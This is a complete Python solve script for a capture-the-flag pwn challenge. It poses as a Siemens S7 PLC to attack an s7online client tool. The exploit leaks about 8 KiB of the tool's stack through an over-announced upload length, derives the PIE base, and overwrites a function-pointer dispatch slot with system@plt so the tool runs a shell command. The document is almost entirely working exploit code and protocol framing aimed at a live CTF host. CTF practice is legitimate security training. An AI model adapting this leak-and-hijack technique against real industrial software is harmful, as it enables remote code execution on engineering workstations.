#!/usr/bin/env python3
"""The Impostor's Answer (Pwn, id=93) — be the PLC, answer s7online.

Vulnerability chain
-------------------
* upload_block() announces a block length `N = strtol(answer)`, then copies the
  chunks it receives into a 0x1008-byte stack buffer.  Only the *received* total
  is bounded; the hex dump afterwards prints `src[0..N)` and `memcpy(&g[0x40],
  src, N)` reads `N` bytes out of `src`.  Sending a short block but announcing
  N = 0x2000 leaks ~8 KiB of the tool's stack, including its PIE pointers.
* If the received length is >= 0x40 and src[0] == 0x70, list_block() is called.
  list_block() dispatches contact opcodes through a function-pointer table that
  lives *before* the MC7 buffer it copied our data into:

      call qword ptr [0x90a0 + ((opcode - 0x58) & 0xff) * 8]

  For opcode 0x79 (contact) the index byte is taken from the next byte, so any
  qword in our block can be selected as the call target.  The first argument is
  `0x90e0 + 0x42`, i.e. a pointer into our own block.

Exploit: upload a block whose first MC7 instruction is
  0x79 <0x70> "cat <flag>" ...
where 0x70 selects the qword at program offset 0x80.  We fill that qword with
`system@plt` (PIE base comes from the leaked return address) and let the tool
run our command.

Usage
-----
    python3 solve.py local      # docker reproduction, reads /w/flag.txt
    python3 solve.py remote     # live: ctf.schlisa.org 32549
"""
import argparse, os, re, select, socket, struct, subprocess, sys, time

HERE = os.path.dirname(os.path.abspath(__file__))
FILES = os.path.join(HERE, "files", "the_impostors_answer")
HOST, PORT = "ctf.schlisa.org", 32549

SYSTEM_PLT = 0x1070
# stable pointers in the leaked upload_block stack frame -> PIE-relative value
PIE_REFS = [
    (0x1048, 0x132A),   # return address into main (after the first upload_block call)
    (0x1050, 0x1480),   # op_none
    (0x1058, 0x1480),
    (0x10C8, 0x1110),   # main
    (0x1188, 0x1390),   # _start
    (0x1048, 0x132A),
]


# --------------------------------------------------------------------------- io
class Stream:
    def __init__(self, fileno, recv, send, close=None):
        self.fd, self._recv, self._send, self._close = fileno, recv, send, close
        self.buf = b""

    def write(self, data):
        self._send(data)

    def _fill(self, timeout):
        r, _, _ = select.select([self.fd], [], [], timeout)
        if not r:
            return False
        d = self._recv()
        if not d:
            raise EOFError("connection closed")
        self.buf += d
        return True

    def read_exact(self, n, timeout=10.0):
        end = time.time() + timeout
        while len(self.buf) < n:
            if not self._fill(max(0.05, end - time.time())):
                raise TimeoutError("wanted %d bytes, have %d" % (n, len(self.buf)))
        out, self.buf = self.buf[:n], self.buf[n:]
        return out

    def read_until_frame(self, marker, timeout=20.0):
        """Skip text (printf output) until `marker`, then return (text, frame)."""
        end = time.time() + timeout
        while marker not in self.buf:
            if time.time() > end:
                raise TimeoutError("frame marker not seen")
            self._fill(0.5)
        i = self.buf.index(marker)
        text, self.buf = self.buf[:i], self.buf[i:]
        while len(self.buf) < 4:
            self._fill(1.0)
        total = struct.unpack(">H", self.buf[2:4])[0]
        while len(self.buf) < total:
            self._fill(5.0)
        frame, self.buf = self.buf[:total], self.buf[total:]
        return text, frame

    def read_quiet(self, quiet=1.0, total=20.0):
        out = self.buf
        self.buf = b""
        end = time.time() + total
        while time.time() < end:
            try:
                got = self._fill(quiet)
            except EOFError:
                break
            if not got:
                break
        out, self.buf = out + self.buf, b""
        return out

    def close(self):
        if self._close:
            self._close()


def local_stream():
    cmd = ["docker", "run", "--rm", "-i", "--platform", "linux/amd64",
           "-v", FILES + ":/w:ro", "-w", "/w", "fission-qa-clang18:noble",
           "/w/ld-linux-x86-64.so.2", "--library-path", "/w", "/w/s7online"]
    p = subprocess.Popen(cmd, stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                         stderr=subprocess.DEVNULL)
    return Stream(p.stdout.fileno(),
                  lambda: os.read(p.stdout.fileno(), 65536),
                  lambda d: os.write(p.stdin.fileno(), d),
                  lambda: p.kill())


def remote_stream():
    s = socket.create_connection((HOST, PORT), timeout=20)
    s.settimeout(20)
    return Stream(s.fileno(), lambda: s.recv(65536), s.sendall, s.close)


# ---------------------------------------------------------------------- protocol
def be16(b, o):
    return struct.unpack(">H", b[o:o + 2])[0]


def ack_frame(ref, func, rest, data=b"", rosctr=3):
    hdr = struct.pack(">BBHHHH", 0x32, rosctr, 0, ref, len(rest) + 1, len(data))
    body = (b"\x00\x00" if rosctr in (2, 3) else b"") + bytes([func]) + rest
    total = 7 + len(hdr) + len(body) + len(data)
    return b"\x03\x00" + struct.pack(">HBB", total, 0x02, 0xF0) + b"\x80" + hdr + body + data


def udata_frame(ref, func, rest, data=b""):
    hdr = struct.pack(">BBHHHH", 0x32, 7, 0, ref, len(rest) + 1, len(data))
    total = 7 + len(hdr) + 1 + len(rest) + len(data)
    return b"\x03\x00" + struct.pack(">HBB", total, 0x02, 0xF0) + b"\x80" + hdr + bytes([func]) + rest + data


def handshake(st):
    cr = st.read_exact(22)
    assert cr[4] == 0x11 and cr[5] == 0xE0, cr.hex()
    st.write(bytes.fromhex("0300001611d00001000100c0010ac1020100c2020102"))
    req = st.read_exact(25)                       # Setup communication
    st.write(ack_frame(be16(req, 0xB), 0xF0, bytes.fromhex("000001000103c0")))
    req = st.read_exact(33)                       # Userdata / Read SZL
    assert req[8] == 7, req.hex()
    data = b"\x00" * 0xE + b"SIMATIC S7 TEST\x00" + b"\x00" * 8
    st.write(udata_frame(be16(req, 0xB), 0, b"\x00" * 11, data.ljust(0x22, b"\x00")))
    _, req0 = st.read_until_frame(b"\x03\x00\x00\x23")   # skip "Module : ..."
    return req0


def start_upload(st, req, announced):
    num = str(announced).encode()
    rest = bytearray(12)
    rest[7] = len(num)                            # params[8] = string length
    rest[8:8 + len(num)] = num                    # params[9..] = digits
    st.write(ack_frame(be16(req, 0xB), 0x1D, bytes(rest)))


def send_chunk(st, req, payload):
    # chunk body: u16 BE length, u16 skipped, payload (memcpy starts at +4)
    data = struct.pack(">HH", len(payload), 0) + payload
    dlen = max(4 + len(payload), len(data))
    st.write(ack_frame(be16(req, 0xB), 0x1E, b"\x00" * 11, data.ljust(dlen, b"\x00")))


def finish_upload(st, req):
    st.write(ack_frame(be16(req, 0xB), 0x1F, b"\x00" * 11, rosctr=2))


def parse_dump(text, nbytes):
    out = bytearray()
    for ln in text.split(b"\n"):
        if b" |" not in ln:
            continue
        mid = ln.split(b" |", 1)[0]
        m = re.match(rb"^[0-9a-fA-F]{4}\s\s", mid)
        if not m:
            continue
        out += bytes(int(x, 16) for x in re.findall(rb"[0-9A-Fa-f]{2}", mid[m.end():]))
    return bytes(out[:nbytes])


def leak(st, req):
    """OB1: announce 0x2000, send 0x40 bytes, then terminate -> hex dump."""
    start_upload(st, req, 0x2000)
    req = st.read_exact(0x19)
    send_chunk(st, req, b"A" * 0x40)
    req = st.read_exact(0x19)
    send_chunk(st, req, b"")
    req = st.read_exact(0x19)
    finish_upload(st, req)
    text, fb1_req = st.read_until_frame(b"\x03\x00\x00\x23")
    return parse_dump(text, 0x2000), fb1_req


def build_block(system, cmd):
    block = bytearray(0x100)
    block[0] = 0x70                              # src[0] == 0x70 -> list_block
    block[0x40] = 0x79                           # contact opcode
    block[0x41] = 0x70                           # index = (0x70-0x58)&0xff = 0x18
    block[0x42:0x42 + len(cmd) + 1] = cmd + b"\x00"   # rdi = program+0x42
    struct.pack_into("<Q", block, (0x18 - 8) * 8, system)   # dispatch slot
    return bytes(block)


def exploit(st, fb1_req, system, cmd):
    dbg = os.environ.get("DBG")
    block = build_block(system, cmd)
    if dbg: print("fb1_req", fb1_req.hex(), "system", hex(system), file=sys.stderr)
    start_upload(st, fb1_req, len(block))
    req = st.read_exact(0x19)
    if dbg: print("chunk req", req.hex(), file=sys.stderr)
    send_chunk(st, req, block)
    req = st.read_exact(0x19)                    # full length announced -> final
    if dbg: print("final req", req.hex(), file=sys.stderr)
    finish_upload(st, req)
    time.sleep(0.6)
    return st.read_quiet(1.0, 20.0)


def main():
    global HOST, PORT
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", nargs="?", default="remote", choices=["local", "remote"])
    ap.add_argument("--host", default=HOST)
    ap.add_argument("--port", type=int, default=PORT)
    args = ap.parse_args()
    HOST, PORT = args.host, args.port
    st = local_stream() if args.mode == "local" else remote_stream()
    try:
        req0 = handshake(st)
        dump, fb1_req = leak(st, req0)
        print("[*] leaked %d stack bytes" % len(dump), file=sys.stderr)
        cands = []
        for off, rel in PIE_REFS:
            v = struct.unpack_from("<Q", dump, off)[0]
            b = v - rel
            if b & 0xFFF == 0 and 0x550000000000 <= b < 0x800000000000:
                cands.append(b)
        if not cands:
            raise SystemExit("could not derive PIE base")
        pie = max(set(cands), key=cands.count)
        print("[*] PIE base = %#x (%d/%d refs agree)" % (pie, cands.count(pie), len(cands)),
              file=sys.stderr)
        cmd = b"cat /w/flag.txt" if args.mode == "local" else b"cat /opt/s7/flag.txt"
        out = exploit(st, fb1_req, pie + SYSTEM_PLT, cmd)
        text = out.decode("latin1", "replace")
        sys.stdout.write(text)
        m = re.search(r"LISATHON\{[^}]*\}", text)
        if m:
            print("FLAG:", m.group(0))
        else:
            print("[-] no flag in output", file=sys.stderr)
            return 1
    finally:
        st.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
